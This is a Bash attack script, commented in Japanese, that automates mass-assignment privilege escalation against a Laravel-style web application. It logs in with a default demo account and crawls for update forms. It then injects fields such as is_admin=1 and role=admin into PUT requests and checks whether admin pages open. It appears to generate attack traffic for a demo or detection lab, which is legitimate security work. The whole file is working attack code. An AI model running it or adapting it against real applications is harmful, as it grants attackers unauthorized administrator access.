#!/bin/bash
# Mass Assignment: 権限昇格
# クロールで発見したPUT/PATCHエンドポイントに隠しフィールドを注入

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== Mass Assignment: 権限昇格 ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールして更新系フォームを発見
log "Step1: サイトをクロールして更新フォームを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

UPDATE_ENDPOINTS=()
log "Step2: PUT/PATCH/POST フォームを探索..."
while IFS= read -r path; do
    BODY=$(get "$path")
    HAS_EDIT=$(echo "$path" | grep -ciE 'edit|profile|settings|account|update')
    # ページには他にもフォーム（ナビのログアウトフォーム等）があるため、
    # parse_forms でフォーム単位に正しく分離してから _method=PUT/PATCH を
    # 持つフォーム（Laravelのメソッド偽装）だけを拾う。
    while IFS="$PARSE_FORMS_IFS" read -r action method has_file field fields; do
        is_put=0
        echo "$fields" | tr ',' '\n' | grep -qiE '^_method$' && \
            echo "$BODY" | grep -qiE 'name="_method"[^>]+value="(PUT|PATCH)"' && is_put=1
        # _tokenしか無いフォーム（ログアウトフォーム等）は除外する
        field_count=$(echo "$fields" | tr ',' '\n' | grep -c .)
        if [ "$is_put" -eq 1 ] || { [ "$HAS_EDIT" -gt 0 ] && [ "$field_count" -gt 1 ]; }; then
            action=$(echo "$action" | strip_origin)
            ok "更新フォーム発見: $path (action=$action)"
            [ -n "$action" ] && UPDATE_ENDPOINTS+=("$action") || UPDATE_ENDPOINTS+=("$path")
        fi
    done < <(echo "$BODY" | parse_forms)
    sleep 0.1
done < <(head -50 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# /users/{id} エンドポイントを優先的にリストの先頭に追加（is_adminが効く脆弱箇所）
USERS_BODY=$(get "/users")
MY_ID=$(echo "$USERS_BODY" | grep -B3 "$EMAIL" | grep -oP '/users/\K\d+' | head -1)
[ -z "$MY_ID" ] && MY_ID=3
ok "自分のユーザーID: $MY_ID"
UPDATE_ENDPOINTS=("/users/$MY_ID" "${UPDATE_ENDPOINTS[@]}")

# 前回の攻撃で昇格したままだと /admin が常に200になり、「403 → 更新 → 200」の流れが
# 残らない。攻撃の前に権限を戻す。/users/{id} に is_admin=0 を送ると mass_assignment
# イベントが余計に記録されるため、正規の管理画面から外す（is_admin 未送信 = false）。
ADMIN_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
    -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/admin")
if [ "$ADMIN_CODE" = "200" ]; then
    CSRF=$(get_csrf "/admin/users/$MY_ID/edit")
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL/admin/users/$MY_ID" \
        --data-urlencode "_token=$CSRF" -d "_method=PUT" -d "name=TestUser" \
        --data-urlencode "email=$EMAIL" -d "is_active=1")
    log "前回の昇格をリセット: HTTP $STATUS"
fi

log "昇格前の管理者ページへのアクセス確認..."
for admin_path in "/admin" "/admin/users"; do
    ADMIN_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL$admin_path")
    if [ "$ADMIN_CODE" = "403" ]; then
        ok "昇格前: $admin_path → HTTP 403"
    else
        warn "昇格前なのに403ではない: $admin_path → HTTP $ADMIN_CODE"
    fi
    sleep 0.2
done
sleep_delay

# クロールで見つからなければよくあるプロフィール系パスを試す
if [ ${#UPDATE_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。プロフィール系パスを試行..."
    FALLBACK=("/users/$MY_ID" "/profile" "/account" "/settings" "/api/me")
    for path in "${FALLBACK[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL$path")
        if [ "$CODE" = "200" ]; then
            ok "更新エンドポイント候補: $path"
            UPDATE_ENDPOINTS+=("$path")
        fi
        sleep 0.2
    done
fi
sleep_delay

# Step3: 各エンドポイントのフォームフィールドを観察して隠しフィールドを注入
PRIVILEGE_FIELDS=(
    "is_admin=1"
    "role=admin"
    "admin=1"
    "is_active=1"
    "is_staff=1"
    "user_type=admin"
    "permission=admin"
    "privilege=high"
)

for endpoint in $(printf '%s\n' "${UPDATE_ENDPOINTS[@]}" | awk '!seen[$0]++' | head -5); do
    log "対象: $endpoint"

    # フォームの既存フィールドを観察
    BODY=$(get "$endpoint")
    EXISTING_FIELDS=$(echo "$BODY" | grep -oP '<input[^>]+name="\K[^"]+' | sort -u)
    ok "既存フィールド: $(echo "$EXISTING_FIELDS" | tr '\n' ' ')"

    CSRF=$(echo "$BODY" | grep -oP 'name="_token" value="\K[^"]+' | head -1)
    [ -z "$CSRF" ] && CSRF=$(get_csrf "/dashboard")

    # 通常の更新（ベースライン）
    log "通常の更新リクエスト（ベースライン）..."
    NORMAL_DATA="_token=${CSRF}&name=TestUser"
    STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
        -X POST "$BASE_URL$endpoint" \
        -d "${NORMAL_DATA}&_method=PUT")
    ok "通常更新: HTTP $STATUS"
    sleep_delay

    # Mass Assignmentを試行
    for field in "${PRIVILEGE_FIELDS[@]}"; do
        STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            -X POST "$BASE_URL$endpoint" \
            -d "${NORMAL_DATA}&_method=PUT&${field}")
        ok "Mass Assignment試行: $field → HTTP $STATUS"
        sleep 0.3
    done

    # 管理者ページにアクセスできるか確認
    log "管理者ページへのアクセス確認..."
    ADMIN_PATHS=("/admin" "/admin/dashboard" "/admin/users" "/dashboard/admin")
    for admin_path in "${ADMIN_PATHS[@]}"; do
        ADMIN_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" -L "$BASE_URL$admin_path")
        if [ "$ADMIN_CODE" = "200" ]; then
            ok "!!! 管理者ページへのアクセス成功: $admin_path (HTTP $ADMIN_CODE) !!!"
        fi
        sleep 0.2
    done
    sleep_delay
done

log "Mass Assignment 攻撃完了"
